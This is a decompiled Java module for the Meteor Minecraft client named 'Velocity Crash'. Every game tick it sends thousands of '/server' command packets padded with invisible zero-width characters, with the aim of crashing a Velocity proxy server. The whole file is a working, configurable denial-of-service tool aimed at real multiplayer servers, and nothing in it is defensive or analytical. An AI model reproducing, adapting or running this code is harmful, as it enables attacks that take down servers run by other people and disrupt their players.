package com.x310.clarity.modules.crashers;

import com.x310.clarity.Main;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.BoolSetting;
import meteordevelopment.meteorclient.settings.IntSetting;
import meteordevelopment.meteorclient.settings.Setting;
import meteordevelopment.meteorclient.settings.SettingGroup;
import meteordevelopment.meteorclient.settings.StringSetting;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.class_634;
import net.minecraft.class_7472;

public class VelocityCrash extends Module {
   private final SettingGroup sg;
   private final Setting<Boolean> disableOnLeave;
   private final Setting<String> serverName;
   private final Setting<Integer> amount;
   private final Setting<Integer> buffer;

   @EventHandler
   private void onGameLeft(GameLeftEvent event) {
      if ((Boolean)this.disableOnLeave.get()) {
         this.toggle();
      }

   }

   public VelocityCrash() {
      super(Main.CRASH_GROUP, "Velocity Crash", "Spams server switch command.");
      this.sg = this.settings.createGroup("Velocity");
      this.disableOnLeave = this.sg.add(((BoolSetting.Builder)((BoolSetting.Builder)((BoolSetting.Builder)(new BoolSetting.Builder()).name("disable-on-leave")).description("Disables spam when you leave a server.")).defaultValue(true)).build());
      this.serverName = this.sg.add(((StringSetting.Builder)((StringSetting.Builder)((StringSetting.Builder)(new StringSetting.Builder()).name("VeloWorld")).description("Do /server to find the world you're currently in")).defaultValue("lobby")).build());
      this.amount = this.sg.add(((IntSetting.Builder)((IntSetting.Builder)((IntSetting.Builder)(new IntSetting.Builder()).name("Amount")).description("Packets every tick.")).defaultValue(10000)).min(1).max(250000).sliderMax(250000).build());
      this.buffer = this.sg.add(((IntSetting.Builder)((IntSetting.Builder)((IntSetting.Builder)(new IntSetting.Builder()).name("Buffer")).description("Buffer length.")).defaultValue(200)).min(0).max(256).sliderMax(256).build());
   }

   @EventHandler
   private void onTick(TickEvent.Post event) {
      if (this.mc.field_1724 != null && this.mc.method_1562() != null) {
         class_634 handler = this.mc.method_1562();
         String var10000 = (String)this.serverName.get();
         String spam = "server " + var10000 + " " + "\u200d".repeat((Integer)this.buffer.get());

         for(int i = 0; i < (Integer)this.amount.get(); ++i) {
            handler.method_52787(new class_7472(spam));
         }

      }
   }
}
